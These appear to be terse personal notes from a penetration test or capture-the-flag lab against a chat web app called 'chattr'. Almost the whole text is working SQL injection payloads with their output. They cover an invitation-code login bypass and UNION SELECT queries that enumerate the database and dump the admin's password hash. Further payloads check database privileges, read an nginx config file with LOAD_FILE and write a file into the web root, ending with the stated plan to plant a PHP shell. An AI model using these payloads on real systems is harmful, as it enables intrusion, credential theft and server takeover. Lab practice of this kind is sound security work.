Invitation Code could by bypass so i used
4letters-4letters-4letters' OR '1'='1 
worked.

Logged in as new user which i just created



') UNION SELECT 1,schema_name,3,4 -- -
') UNION SELECT 1,2,3,4 from INFORMATION_SCHEMA.SCHEMATA -- -



') UNION SELECT 1,2,database(),4 -- -


') UNION SELECT 1,2,table_name,4
FROM information_schema.tables
WHERE table_schema='chattr'-- -

Users
InvitationCodes
Messages

') UNION SELECT 1,2,column_name,4
FROM information_schema.columns
WHERE table_schema='chattr'
AND table_name='users'-- -

UserID
Username
Password
InvitationCode
AccountCreated


') UNION SELECT 1,2,CONCAT(Username, ' : ', Password),4 FROM chattr.Users-- -


admin : $argon2i$v=19$m=2048,t=4,p=3$dk4wdDBraE0zZVllcEUudA$CdU8zKxmToQybvtHfs1d5nHzjxw9DhkdcVToq6HTgvU




') UNION SELECT 1, 2, user(), 4-- - ====== chattr_dbUser@localhost

') UNION SELECT 1, 2, super_priv, 4 FROM mysql.user WHERE user="chattr_dbUser"-- -





') UNION SELECT 1,2,LOAD_FILE('/etc/nginx/sites-enabled/default'),4-- -




') union select 1,2,'file written successfully!',4 into outfile '/var/www/chattr-prod/proof.txt'-- -
Worked now i will write my php shell and make it work


![[Pasted image 20261125130233.png]]